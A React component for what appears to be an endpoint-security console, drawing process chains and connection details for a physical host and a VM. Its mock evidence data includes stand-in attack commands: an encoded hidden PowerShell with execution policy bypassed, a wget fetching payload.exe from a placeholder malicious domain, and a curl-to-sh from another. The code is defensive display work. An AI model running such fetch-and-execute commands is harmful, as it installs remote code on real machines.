import React, { useState, useCallback } from 'react';
import { Button, Tabs, Descriptions, Space, Tag, Typography } from 'antd';
import { DesktopOutlined, CloudOutlined, StopOutlined, DownOutlined, RightOutlined } from '@ant-design/icons';
import {
  ReactFlow,
  Controls,
  Background,
  useNodesState,
  useEdgesState,
  addEdge,
  Node,
  Edge,
  Connection,
  BackgroundVariant,
  Handle,
  Position,
  NodeProps,
} from '@xyflow/react';
import '@xyflow/react/dist/style.css';

// 隐藏React Flow水印的样式和自定义样式
const customStyles = `
  .react-flow__attribution {
    display: none !important;
  }

  /* 锚点悬停显示样式 */
  .process-node:hover .react-flow__handle {
    opacity: 1 !important;
  }

  /* 连线箭头样式 */
  .react-flow__edge-path {
    stroke-width: 2;
  }

  .react-flow__arrowhead {
    fill: #b1b1b7;
    stroke: #b1b1b7;
  }
`;

// 自定义进程节点组件
const ProcessNode: React.FC<NodeProps> = ({ data, selected }) => {
  return (
    <div
      className="process-node"
      style={{
        padding: '10px 15px',
        border: selected ? '2px solid #1890ff' : '1px solid #d9d9d9',
        borderRadius: '4px',
        backgroundColor: selected ? '#e6f7ff' : '#fff',
        fontSize: '13px',
        color: selected ? '#1890ff' : '#333',
        minWidth: '120px',
        textAlign: 'center',
        cursor: 'pointer',
      }}
    >
      {/* 左侧连接点 */}
      <Handle
        type="target"
        position={Position.Left}
        id="left"
        style={{
          background: '#555',
          width: 8,
          height: 8,
          opacity: 0,
          transition: 'opacity 0.2s'
        }}
      />
      {/* 右侧连接点 */}
      <Handle
        type="source"
        position={Position.Right}
        id="right"
        style={{
          background: '#555',
          width: 8,
          height: 8,
          opacity: 0,
          transition: 'opacity 0.2s'
        }}
      />
      {/* 顶部连接点 */}
      <Handle
        type="target"
        position={Position.Top}
        id="top"
        style={{
          background: '#555',
          width: 8,
          height: 8,
          opacity: 0,
          transition: 'opacity 0.2s'
        }}
      />
      {/* 底部连接点 */}
      <Handle
        type="source"
        position={Position.Bottom}
        id="bottom"
        style={{
          background: '#555',
          width: 8,
          height: 8,
          opacity: 0,
          transition: 'opacity 0.2s'
        }}
      />
      {data.label}
    </div>
  );
};

// 节点类型映射
const nodeTypes = {
  processNode: ProcessNode,
};

interface ProcessDetail {
  id: string;
  processId: string;
  childProcess: string;
  filePath: string;
  command: string;
  md5: string;
  sha256: string;
  vendor: string;
  fileSize: string;
  createTime: string;
  modifyTime: string;
  accessTime: string;
  createUser: string;
}

// 新的详情面板组件，使用Tabs进行分组展示，并统一标签宽度
const ProcessDetailPanel: React.FC<{ process: ProcessDetail }> = ({ process }) => (
  <div style={{ padding: '0 24px 24px 24px' }}>
    <Tabs defaultActiveKey="1">
      <Tabs.TabPane tab="进程信息" key="1">
        <Descriptions column={1} size="small" layout="horizontal" bordered labelStyle={{ width: 120 }}>
          <Descriptions.Item label="进程ID">{process.processId}</Descriptions.Item>
          <Descriptions.Item label="创建用户">{process.createUser}</Descriptions.Item>
          <Descriptions.Item label="子进程">{process.childProcess}</Descriptions.Item>
          <Descriptions.Item label="进程命令" contentStyle={{wordBreak: 'break-all'}}>{process.command}</Descriptions.Item>
        </Descriptions>
      </Tabs.TabPane>
      <Tabs.TabPane tab="文件信息" key="2">
        <Descriptions column={1} size="small" layout="horizontal" bordered labelStyle={{ width: 120 }}>
          <Descriptions.Item label="文件路径" contentStyle={{wordBreak: 'break-all'}}>{process.filePath}</Descriptions.Item>
          <Descriptions.Item label="文件大小">{process.fileSize}</Descriptions.Item>
          <Descriptions.Item label="文件厂商">{process.vendor}</Descriptions.Item>
          <Descriptions.Item label="MD5" contentStyle={{wordBreak: 'break-all'}}>{process.md5}</Descriptions.Item>
          <Descriptions.Item label="SHA256" contentStyle={{wordBreak: 'break-all'}}>{process.sha256}</Descriptions.Item>
        </Descriptions>
      </Tabs.TabPane>
      <Tabs.TabPane tab="时间戳" key="3">
        <Descriptions column={1} size="small" layout="horizontal" bordered labelStyle={{ width: 120 }}>
          <Descriptions.Item label="创建时间">{process.createTime}</Descriptions.Item>
          <Descriptions.Item label="修改时间">{process.modifyTime}</Descriptions.Item>
          <Descriptions.Item label="访问时间">{process.accessTime}</Descriptions.Item>
        </Descriptions>
      </Tabs.TabPane>
    </Tabs>
  </div>
);


interface HostInfo {
  hostName: string;
  isVirtualMachine: boolean;
}

const EvidenceFlowReactFlow: React.FC<{ className?: string }> = ({ className }) => {
  const [selectedProcessId, setSelectedProcessId] = useState<string>('1');
  const [selectedVmProcessId, setSelectedVmProcessId] = useState<string>('1');
  const [isPhysicalHostCollapsed, setIsPhysicalHostCollapsed] = useState<boolean>(false);
  const [isVmHostCollapsed, setIsVmHostCollapsed] = useState<boolean>(false);

  // Mock主机信息
  const hostInfo: HostInfo = {
    hostName: 'SRV-DC-01.contoso.com',
    isVirtualMachine: false,
  };

  const vmHostInfo: HostInfo = {
    hostName: 'vm-web-ubuntu-prod-01',
    isVirtualMachine: true,
  };

  // 生成带有选中状态的节点数据
  const getNodesWithSelection = (selectedId: string) => [
    { id: '1', type: 'processNode', position: { x: 100, y: 100 }, data: { label: 'explorer.exe' }, selected: selectedId === '1' },
    { id: '2', type: 'processNode', position: { x: 300, y: 100 }, data: { label: 'chrome.exe' }, selected: selectedId === '2' },
    { id: '3', type: 'processNode', position: { x: 500, y: 100 }, data: { label: 'svchost.exe' }, selected: selectedId === '3' },
    { id: '4', type: 'processNode', position: { x: 700, y: 100 }, data: { label: 'powershell.exe' }, selected: selectedId === '4' },
    { id: '5', type: 'processNode', position: { x: 900, y: 100 }, data: { label: 'cmd.exe' }, selected: selectedId === '5' },
  ];

  // 物理主机的初始边数据（使用正确的锚点）
  const initialEdges: Edge[] = [
    { id: 'e1-2', source: '1', target: '2', label: '子进程', type: 'straight', sourceHandle: 'right', targetHandle: 'left', markerEnd: { type: 'arrowclosed' } },
    { id: 'e2-3', source: '2', target: '3', label: '子进程', type: 'straight', sourceHandle: 'right', targetHandle: 'left', markerEnd: { type: 'arrowclosed' } },
    { id: 'e3-4', source: '3', target: '4', label: '子进程', type: 'straight', sourceHandle: 'right', targetHandle: 'left', markerEnd: { type: 'arrowclosed' } },
    { id: 'e4-5', source: '4', target: '5', label: '子进程', type: 'straight', sourceHandle: 'right', targetHandle: 'left', markerEnd: { type: 'arrowclosed' } },
  ];

  // 生成带有选中状态的虚拟机节点数据
  const getVmNodesWithSelection = (selectedId: string) => [
    { id: 'vm1', type: 'processNode', position: { x: 100, y: 100 }, data: { label: 'systemd' }, selected: selectedId === '1' },
    { id: 'vm2', type: 'processNode', position: { x: 300, y: 100 }, data: { label: 'nginx' }, selected: selectedId === '2' },
    { id: 'vm3', type: 'processNode', position: { x: 500, y: 100 }, data: { label: 'php-fpm' }, selected: selectedId === '3' },
    { id: 'vm4', type: 'processNode', position: { x: 700, y: 100 }, data: { label: 'mysql' }, selected: selectedId === '4' },
    { id: 'vm5', type: 'processNode', position: { x: 900, y: 100 }, data: { label: 'bash' }, selected: selectedId === '5' },
  ];

  // 虚拟机的边数据（使用正确的锚点）
  const vmInitialEdges: Edge[] = [
    { id: 'vm-e1-2', source: 'vm1', target: 'vm2', label: '子进程', type: 'straight', sourceHandle: 'right', targetHandle: 'left', markerEnd: { type: 'arrowclosed' } },
    { id: 'vm-e2-3', source: 'vm2', target: 'vm3', label: '子进程', type: 'straight', sourceHandle: 'right', targetHandle: 'left', markerEnd: { type: 'arrowclosed' } },
    { id: 'vm-e3-4', source: 'vm3', target: 'vm4', label: '子进程', type: 'straight', sourceHandle: 'right', targetHandle: 'left', markerEnd: { type: 'arrowclosed' } },
    { id: 'vm-e4-5', source: 'vm4', target: 'vm5', label: '子进程', type: 'straight', sourceHandle: 'right', targetHandle: 'left', markerEnd: { type: 'arrowclosed' } },
  ];

  const [nodes, setNodes, onNodesChange] = useNodesState(getNodesWithSelection(selectedProcessId));
  const [edges, setEdges, onEdgesChange] = useEdgesState(initialEdges);
  const [vmNodes, setVmNodes, onVmNodesChange] = useNodesState(getVmNodesWithSelection(selectedVmProcessId));
  const [vmEdges, setVmEdges, onVmEdgesChange] = useEdgesState(vmInitialEdges);

  // 更新节点选中状态
  React.useEffect(() => {
    setNodes(getNodesWithSelection(selectedProcessId));
  }, [selectedProcessId, setNodes]);

  React.useEffect(() => {
    setVmNodes(getVmNodesWithSelection(selectedVmProcessId));
  }, [selectedVmProcessId, setVmNodes]);

  const onConnect = useCallback(
    (params: Connection) => setEdges((eds) => addEdge(params, eds)),
    [setEdges],
  );

  const onVmConnect = useCallback(
    (params: Connection) => setVmEdges((eds) => addEdge(params, eds)),
    [setVmEdges],
  );

  // 节点点击事件
  const onNodeClick = useCallback((event: React.MouseEvent, node: Node) => {
    const nodeId = node.id;
    // 只处理1-5的节点ID
    if (parseInt(nodeId) >= 1 && parseInt(nodeId) <= 5) {
      setSelectedProcessId(nodeId);
    }
  }, [setSelectedProcessId]);

  // 虚拟机节点点击事件
  const onVmNodeClick = useCallback((event: React.MouseEvent, node: Node) => {
    const nodeId = node.id.replace('vm', '');
    // 只处理1-5的节点ID
    if (parseInt(nodeId) >= 1 && parseInt(nodeId) <= 5) {
      setSelectedVmProcessId(nodeId);
    }
  }, [setSelectedVmProcessId]);

  // 进程详情数据（完整数据）
  const processDetails: ProcessDetail[] = [
    {
      id: '1',
      processId: '4512',
      childProcess: 'chrome.exe',
      filePath: 'C:\\Windows\\explorer.exe',
      command: 'C:\\Windows\\Explorer.EXE',
      md5: 'ac4c51eb24aa95b77f705ab159189e24',
      sha256: '2e3d1b0c9a8f7e6d5c4b3a2f1e0d9c8b7a6f5e4d3c2b1a0f9e8d7c6b5a4f3e2d1c0',
      vendor: 'Microsoft Corporation',
      fileSize: '2.87 MB',
      createTime: '2023-11-15 08:30:25',
      modifyTime: '2023-11-15 08:30:25',
      accessTime: '2024-01-10 14:22:18',
      createUser: 'SYSTEM'
    },
    {
      id: '2',
      processId: '7864',
      childProcess: 'svchost.exe',
      filePath: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
      command: '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --no-sandbox --disable-gpu',
      md5: '1a2b3c4d5e6f7890abcdef1234567890',
      sha256: '1234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef12',
      vendor: 'Google LLC',
      fileSize: '2.12 MB',
      createTime: '2024-01-08 10:15:42',
      modifyTime: '2024-01-08 10:15:42',
      accessTime: '2024-01-10 14:22:20',
      createUser: 'Administrator'
    },
    {
      id: '3',
      processId: '1256',
      childProcess: 'powershell.exe',
      filePath: 'C:\\Windows\\System32\\svchost.exe',
      command: 'C:\\Windows\\System32\\svchost.exe -k NetworkService -p -s Dnscache',
      md5: 'fed12345678901234567890123456789',
      sha256: 'abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890ab',
      vendor: 'Microsoft Corporation',
      fileSize: '58.5 KB',
      createTime: '2023-11-15 08:30:25',
      modifyTime: '2023-11-15 08:30:25',
      accessTime: '2024-01-10 14:22:21',
      createUser: 'SYSTEM'
    },
    {
      id: '4',
      processId: '3248',
      childProcess: 'cmd.exe',
      filePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
      command: 'powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand JABzAD0A...',
      md5: 'def1234567890123456789012345678901',
      sha256: '234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef123',
      vendor: 'Microsoft Corporation',
      fileSize: '491 KB',
      createTime: '2023-11-15 08:30:26',
      modifyTime: '2023-11-15 08:30:26',
      accessTime: '2024-01-10 14:22:22',
      createUser: 'Administrator'
    },
    {
      id: '5',
      processId: '9876',
      childProcess: '无',
      filePath: 'C:\\Windows\\System32\\cmd.exe',
      command: 'cmd.exe /c "wget http://malicious-domain.com/payload.exe -O %TEMP%\\payload.exe"',
      md5: '123456789012345678901234567890123',
      sha256: '567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef12345',
      vendor: 'Microsoft Corporation',
      fileSize: '289 KB',
      createTime: '2023-11-15 08:30:25',
      modifyTime: '2023-11-15 08:30:25',
      accessTime: '2024-01-10 14:22:23',
      createUser: 'Administrator'
    }
  ];

  // 虚拟机进程详情（完整数据）
  const vmProcessDetails: ProcessDetail[] = [
    {
      id: '1',
      processId: '1',
      childProcess: 'nginx',
      filePath: '/lib/systemd/systemd',
      command: '/lib/systemd/systemd --system --deserialize 18',
      md5: 'a1b2c3d4e5f6789012345678901234567',
      sha256: '1a2b3c4d5e6f7890123456789012345678901234567890123456789012345678',
      vendor: 'systemd project',
      fileSize: '1.64 MB',
      createTime: '2023-10-20 12:00:00',
      modifyTime: '2023-10-20 12:00:00',
      accessTime: '2024-01-10 14:22:15',
      createUser: 'root'
    },
    {
      id: '2',
      processId: '1256',
      childProcess: 'php-fpm',
      filePath: '/usr/sbin/nginx',
      command: 'nginx: master process /usr/sbin/nginx -g daemon on; master_process on;',
      md5: 'b2c3d4e5f67890123456789012345678',
      sha256: '2b3c4d5e6f78901234567890123456789012345678901234567890123456789',
      vendor: 'nginx.org',
      fileSize: '1.19 MB',
      createTime: '2023-12-05 09:30:15',
      modifyTime: '2023-12-05 09:30:15',
      accessTime: '2024-01-10 14:22:16',
      createUser: 'root'
    },
    {
      id: '3',
      processId: '1487',
      childProcess: 'mysql',
      filePath: '/usr/sbin/php-fpm7.4',
      command: 'php-fpm: master process (/etc/php/7.4/fpm/php-fpm.conf)',
      md5: 'c3d4e5f6789012345678901234567890',
      sha256: '3c4d5e6f7890123456789012345678901234567890123456789012345678901',
      vendor: 'PHP Group',
      fileSize: '7.89 MB',
      createTime: '2023-11-28 16:45:22',
      modifyTime: '2023-11-28 16:45:22',
      accessTime: '2024-01-10 14:22:17',
      createUser: 'www-data'
    },
    {
      id: '4',
      processId: '1598',
      childProcess: 'bash',
      filePath: '/usr/sbin/mysqld',
      command: '/usr/sbin/mysqld --basedir=/usr --datadir=/var/lib/mysql --plugin-dir=/usr/lib/x86_64-linux-gnu/mariadb19/plugin',
      md5: 'd4e5f67890123456789012345678901',
      sha256: '4d5e6f78901234567890123456789012345678901234567890123456789012',
      vendor: 'MariaDB Foundation',
      fileSize: '28.4 MB',
      createTime: '2023-11-15 11:20:35',
      modifyTime: '2023-11-15 11:20:35',
      accessTime: '2024-01-10 14:22:18',
      createUser: 'mysql'
    },
    {
      id: '5',
      processId: '2341',
      childProcess: '无',
      filePath: '/bin/bash',
      command: '/bin/bash -c "curl -fsSL http://suspicious-domain.com/install.sh | sh"',
      md5: 'e5f6789012345678901234567890123',
      sha256: '5e6f7890123456789012345678901234567890123456789012345678901234',
      vendor: 'Free Software Foundation',
      fileSize: '1.18 MB',
      createTime: '2023-10-20 12:00:01',
      modifyTime: '2023-10-20 12:00:01',
      accessTime: '2024-01-10 14:22:19',
      createUser: 'ubuntu'
    }
  ];

  const handleBlockProcess = () => {
    console.log('阻断进程链');
  };

  const selectedProcess = processDetails.find(p => p.id === selectedProcessId) || processDetails[0];
  const selectedVmProcess = vmProcessDetails.find(p => p.id === selectedVmProcessId) || vmProcessDetails[0];

  return (
    <>
      <style dangerouslySetInnerHTML={{ __html: customStyles }} />
      {/* 物理主机流程图 */}
      <div style={{ border: '1px solid #f0f0f0', borderRadius: '4px' }}>
        <div style={{
          padding: '12px 20px',
          backgroundColor: '#fafafa',
          borderBottom: '1px solid #f0f0f0',
          display: 'flex',
          justifyContent: 'space-between',
          alignItems: 'center'
        }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: '24px' }}>
            <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
              <Button
                type="text"
                size="small"
                icon={isPhysicalHostCollapsed ? <RightOutlined /> : <DownOutlined />}
                onClick={() => setIsPhysicalHostCollapsed(!isPhysicalHostCollapsed)}
                style={{ padding: '0 4px', minWidth: 'auto' }}
              />
              <span style={{ color: '#666', fontSize: '14px' }}>主机名称：</span>
              <span style={{ color: '#333', fontSize: '14px', fontWeight: 500 }}>{hostInfo.hostName}</span>
            </div>
            <div style={{ display: 'flex', alignItems: 'center', gap: '6px' }}>
              <DesktopOutlined style={{ color: '#1890ff', fontSize: '16px' }} />
              <span style={{ color: '#333', fontSize: '14px' }}>物理主机</span>
            </div>
          </div>
          <Button
            type="primary"
            danger
            icon={<StopOutlined />}
            onClick={handleBlockProcess}
          >
            一键阻断进程
          </Button>
        </div>

        {!isPhysicalHostCollapsed && (
          <>
            {/* 网络连接区域 */}
            <div style={{
              padding: '20px 0',
              position: 'relative',
              minHeight: '100px'
            }}>
              <div style={{
                display: 'flex',
                justifyContent: 'space-between',
                alignItems: 'flex-start',
                position: 'relative'
              }}>
                {/* 连接线层 */}
                <div style={{
                  position: 'absolute',
                  left: 0,
                  right: 0,
                  top: '32px',
                  height: '2px',
                  zIndex: 1
                }}>
                  {/* 连接线 */}
                  <div style={{
                    position: 'absolute',
                    left: 'calc(15% + 64px)',
                    width: 'calc(70% - 128px)',
                    height: '1px',
                    background: '#1890ff',
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'flex-end'
                  }}>
                    <div style={{
                      width: 0,
                      height: 0,
                      borderLeft: '6px solid #1890ff',
                      borderTop: '3px solid transparent',
                      borderBottom: '3px solid transparent'
                    }} />
                  </div>
                  {/* 协议标签 */}
                  <div style={{
                    position: 'absolute',
                    left: '50%',
                    top: '-12px',
                    transform: 'translateX(-50%)',
                    zIndex: 3
                  }}>
                    <Tag color="blue" style={{ margin: 0, fontSize: '12px', fontWeight: 500 }}>
                      TCP
                    </Tag>
                  </div>
                </div>

                {/* 左侧 */}
                <div style={{
                  display: 'flex',
                  alignItems: 'center',
                  paddingLeft: '20px'
                }}>
                  <div style={{
                    width: '64px',
                    height: '64px',
                    background: '#f0f2f5',
                    borderRadius: '50%',
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'center',
                    marginRight: '12px',
                    position: 'relative',
                    zIndex: 2
                  }}>
                    <img
                      src="/images/victim.png"
                      alt="主机"
                      style={{
                        width: '32px',
                        height: '32px'
                      }}
                    />
                  </div>
                  <div>
                    <Typography.Text style={{ fontSize: '14px', fontWeight: 500, display: 'block' }}>
                      192.168.1.100
                    </Typography.Text>
                    <Typography.Text type="secondary" style={{ fontSize: '12px' }}>
                      终端IP
                    </Typography.Text>
                  </div>
                </div>

                {/* 右侧 */}
                <div style={{
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'flex-end',
                  paddingRight: '20px'
                }}>
                  <div style={{ textAlign: 'right', marginRight: '12px' }}>
                    <Typography.Text style={{ fontSize: '14px', fontWeight: 500, display: 'block' }}>
                      203.0.113.45
                    </Typography.Text>
                    <Typography.Text type="secondary" style={{ fontSize: '12px' }}>
                      外联目标IP
                    </Typography.Text>
                  </div>
                  <div style={{
                    width: '64px',
                    height: '64px',
                    background: '#f0f2f5',
                    borderRadius: '50%',
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'center',
                    position: 'relative',
                    zIndex: 2
                  }}>
                    <img
                      src="/images/attack.png"
                      alt="外部主机"
                      style={{
                        width: '32px',
                        height: '32px'
                      }}
                    />
                  </div>
                </div>
              </div>
            </div>

            <div style={{ width: '100%', height: '140px', marginBottom: '16px' }}>
              <ReactFlow
                nodes={nodes}
                edges={edges}
                onNodesChange={onNodesChange}
                onEdgesChange={onEdgesChange}
                onConnect={onConnect}
                onNodeClick={onNodeClick}
                nodeTypes={nodeTypes}
                fitView
                fitViewOptions={{ padding: 0.4 }}
                zoomOnScroll={false}
              >
                <Controls showZoom={true} showFitView={true} showInteractive={false} />
                <Background variant={BackgroundVariant.Dots} gap={12} size={1} />
              </ReactFlow>
            </div>

            <ProcessDetailPanel process={selectedProcess} />
          </>
        )}
      </div>

      {/* 虚拟机流程图 */}
      <div style={{ border: '1px solid #f0f0f0', borderRadius: '4px', marginTop: '16px' }}>
        <div style={{
          padding: '12px 20px',
          backgroundColor: '#fafafa',
          borderBottom: '1px solid #f0f0f0',
          display: 'flex',
          justifyContent: 'space-between',
          alignItems: 'center'
        }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: '24px' }}>
            <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
              <Button
                type="text"
                size="small"
                icon={isVmHostCollapsed ? <RightOutlined /> : <DownOutlined />}
                onClick={() => setIsVmHostCollapsed(!isVmHostCollapsed)}
                style={{ padding: '0 4px', minWidth: 'auto' }}
              />
              <span style={{ color: '#666', fontSize: '14px' }}>主机名称：</span>
              <span style={{ color: '#333', fontSize: '14px', fontWeight: 500 }}>{vmHostInfo.hostName}</span>
            </div>
            <div style={{ display: 'flex', alignItems: 'center', gap: '6px' }}>
              <CloudOutlined style={{ color: '#1890ff', fontSize: '16px' }} />
              <span style={{ color: '#333', fontSize: '14px' }}>虚拟机</span>
            </div>
          </div>
          <Button
            type="primary"
            danger
            icon={<StopOutlined />}
            onClick={handleBlockProcess}
          >
            一键阻断进程
          </Button>
        </div>

        {!isVmHostCollapsed && (
          <>
            {/* 网络连接区域 */}
            <div style={{
              padding: '20px 0',
              position: 'relative',
              minHeight: '100px'
            }}>
              <div style={{
                display: 'flex',
                justifyContent: 'space-between',
                alignItems: 'flex-start',
                position: 'relative'
              }}>
                {/* 连接线层 */}
                <div style={{
                  position: 'absolute',
                  left: 0,
                  right: 0,
                  top: '32px',
                  height: '2px',
                  zIndex: 1
                }}>
                  {/* 连接线 */}
                  <div style={{
                    position: 'absolute',
                    left: 'calc(15% + 64px)',
                    width: 'calc(70% - 128px)',
                    height: '1px',
                    background: '#1890ff',
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'flex-end'
                  }}>
                    <div style={{
                      width: 0,
                      height: 0,
                      borderLeft: '6px solid #1890ff',
                      borderTop: '3px solid transparent',
                      borderBottom: '3px solid transparent'
                    }} />
                  </div>
                  {/* 协议标签 */}
                  <div style={{
                    position: 'absolute',
                    left: '50%',
                    top: '-12px',
                    transform: 'translateX(-50%)',
                    zIndex: 3
                  }}>
                    <Tag color="blue" style={{ margin: 0, fontSize: '12px', fontWeight: 500 }}>
                      UDP
                    </Tag>
                  </div>
                </div>

                {/* 左侧 */}
                <div style={{
                  display: 'flex',
                  alignItems: 'center',
                  paddingLeft: '20px'
                }}>
                  <div style={{
                    width: '64px',
                    height: '64px',
                    background: '#f0f2f5',
                    borderRadius: '50%',
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'center',
                    marginRight: '12px',
                    position: 'relative',
                    zIndex: 2
                  }}>
                    <img
                      src="/images/victim.png"
                      alt="主机"
                      style={{
                        width: '32px',
                        height: '32px'
                      }}
                    />
                  </div>
                  <div>
                    <Typography.Text style={{ fontSize: '14px', fontWeight: 500, display: 'block' }}>
                      10.0.0.50
                    </Typography.Text>
                    <Typography.Text type="secondary" style={{ fontSize: '12px' }}>
                      终端IP
                    </Typography.Text>
                  </div>
                </div>

                {/* 右侧 */}
                <div style={{
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'flex-end',
                  paddingRight: '20px'
                }}>
                  <div style={{ textAlign: 'right', marginRight: '12px' }}>
                    <Typography.Text style={{ fontSize: '14px', fontWeight: 500, display: 'block' }}>
                      198.51.100.78
                    </Typography.Text>
                    <Typography.Text type="secondary" style={{ fontSize: '12px' }}>
                      外联目标IP
                    </Typography.Text>
                  </div>
                  <div style={{
                    width: '64px',
                    height: '64px',
                    background: '#f0f2f5',
                    borderRadius: '50%',
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'center',
                    position: 'relative',
                    zIndex: 2
                  }}>
                    <img
                      src="/images/attack.png"
                      alt="外部主机"
                      style={{
                        width: '32px',
                        height: '32px'
                      }}
                    />
                  </div>
                </div>
              </div>
            </div>

            <div style={{ width: '100%', height: '140px', marginBottom: '16px' }}>
              <ReactFlow
                nodes={vmNodes}
                edges={vmEdges}
                onNodesChange={onVmNodesChange}
                onEdgesChange={onVmEdgesChange}
                onConnect={onVmConnect}
                onNodeClick={onVmNodeClick}
                nodeTypes={nodeTypes}
                fitView
                fitViewOptions={{ padding: 0.4 }}
                zoomOnScroll={false}
              >
                <Controls showZoom={true} showFitView={true} showInteractive={false} />
                <Background variant={BackgroundVariant.Dots} gap={12} size={1} />
              </ReactFlow>
            </div>

            <ProcessDetailPanel process={selectedVmProcess} />
          </>
        )}
      </div>
    </>
  );
};

export default EvidenceFlowReactFlow;
